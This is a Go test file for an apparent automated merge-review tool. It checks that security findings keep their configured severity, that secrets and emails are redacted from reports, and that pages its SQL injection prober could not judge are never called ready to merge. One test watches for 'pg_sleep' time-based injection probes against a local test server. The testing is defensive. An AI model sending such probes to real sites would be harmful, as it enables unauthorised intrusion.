			reg, report.Configure(nil), &run, nil, []local.Decision{}, "", "runner.js", time.Hour)
		first, _, _ := strings.Cut(run.Markdown(), "\n\n")
		return first
	}
	require.Contains(t, answer(nil, nil), "Ready to merge", "the control: nothing is missing")
	require.Contains(t, answer(nil, errors.New("the log is not complete")), "Could not tell")
	require.NotContains(t, answer(errors.New("the daemon refused"), nil), "Ready to merge")
	require.Contains(t, answer(errors.New("the daemon refused"), nil), "Could not tell")
}

// A project that set the comparison to fail does not get past it because the
// comparison was impossible.
func TestSecurityFindings_AGapHasTheLevelOfTheComparison(t *testing.T) {
	for _, level := range []report.Level{report.LevelFail, report.LevelWarn} {
		reg := security.NewRegistry()
		reg.Register(sideeffect.New())
		e := testEnv()
		require.True(t, e.Redactor.Register("hunter2-hunter2"))
		run := report.Run{URL: "http://twin.local", Golden: "g"}
		policy := report.Configure(nil)
		policy.Security = map[report.PolicyKey]report.Level{sideeffect.RuleExternalCall: level}
		onlyBefore := env.WorkflowResult{Workflow: "pay hunter2-hunter2"}
		onlyBefore.Outcome.Verdict = "pass"
		got := securityFindings(context.Background(), e, &fakeReader{profile: codeProfile(),
			baselineTwin: &env.BaselineTwin{Workflows: []env.WorkflowResult{onlyBefore}, TornDown: true}},
			reg, policy, &run, nil, []local.Decision{}, "", "runner.js", time.Hour)
		require.Len(t, got, 1)
		require.Equal(t, level, got[0].Level)
		require.Contains(t, got[0].Detail, "task pay ")
		require.NotContains(t, got[0].Detail, "hunter2")
		run.Findings = got
		require.Equal(t, level == report.LevelFail, run.Verdict() == report.VerdictFail)
	}
}

// The real prober's note, in the report a person reads. A page that it could not
// judge must never stand under "Ready to merge", and a page that it could judge
// must, or the test proves nothing about the note.
func TestSecurityFindings_AnUnjudgedPageIsNeverReadyToMerge(t *testing.T) {
	t.Parallel()
	for name, tc := range map[string]struct {
		page   func(asked int32)
		judged bool
	}{
		// The first proof waits three seconds, and gives up after five answers.
		"too slow": {page: func(asked int32) {
			if asked <= 5 {
				time.Sleep(3100 * time.Millisecond)
			}
		}},
		"no answer": {page: func(int32) { panic(http.ErrAbortHandler) }},
		"quick":     {page: func(int32) {}, judged: true},
	} {
		t.Run(name, func(t *testing.T) {
			t.Parallel()
			var sleeps atomic.Int32
			srv := httptest.NewServer(http.HandlerFunc(func(_ http.ResponseWriter, r *http.Request) {
				if strings.Contains(r.URL.Query().Get("q"), "pg_sleep") {
					tc.page(sleeps.Add(1))
				}
			}))
			defer srv.Close()
			reg := security.NewRegistry()
			reg.Register(injection.New())
			reached := explore.Exploration{Name: "the search page"}
			reached.Outcome.Verdict, reached.Evidence.Trace = "pass", "/art/search.trace.zip"
			reached.Visited = []string{srv.URL + "/search?q=chair"}
			run := report.Run{
				URL: srv.URL, NothingToCheck: "no workflow covers this change",
				Exploration: &report.Exploration{Declared: []string{reached.Name}, Results: []explore.Exploration{reached}},
			}

			got := securityFindings(context.Background(), testEnv(),
				&fakeReader{profile: codeProfile()}, reg, report.Configure(nil), &run, nil, nil, "", "", 0)

			require.Empty(t, got)
			text := run.Markdown()
			if tc.judged {
				require.Empty(t, run.Notes)
				require.Contains(t, text, "Ready to merge")
				return
			}
			require.Len(t, run.Notes, 1)
			require.Contains(t, run.Notes[0], `could not test GET /search parameter "q"`)
			require.Contains(t, text, "Could not tell if this is ready to merge")
			require.NotContains(t, text, "Ready to merge")
		})
	}
}

// Whoever can read the project reads the report of a CI run.
func TestSecurityFindings_AValueInWhyAStepDidNotRunStaysOut(t *testing.T) {
	x := explore.Exploration{Name: "Key (email)=(ann@shop.corp)"}
	x.Outcome.Verdict = "blocked"
	pass := &report.Exploration{Declared: []string{"g"}, Results: []explore.Exploration{x}}
	m := &schema.Manifest{Security: &schema.Security{Access: &schema.SecurityAccess{Objects: []schema.AccessObject{{ID: "1"}}}}}
	reg := security.NewRegistry()
	reg.Register(sideeffect.New())
	run := report.Run{URL: "http://twin.local", Golden: "g", Exploration: pass, AccessProbe: pass}
	e := testEnv()
	e.Getenv = func(k string) string { return map[string]string{"CI": "true"}[k] }
	got := securityFindings(context.Background(), e, &fakeReader{profile: codeProfile(), baselineTwin: &env.BaselineTwin{TornDown: true}},
		reg, report.Configure(nil), &run, m, []local.Decision{}, "", "runner.js", time.Hour)
	require.Len(t, got, 1)
	require.Contains(t, got[0].Detail, "the exploration did not run on this change")
	require.Contains(t, got[0].Detail, "the access check did not run on this change")
	require.NotContains(t, got[0].Detail, "ann@")
}
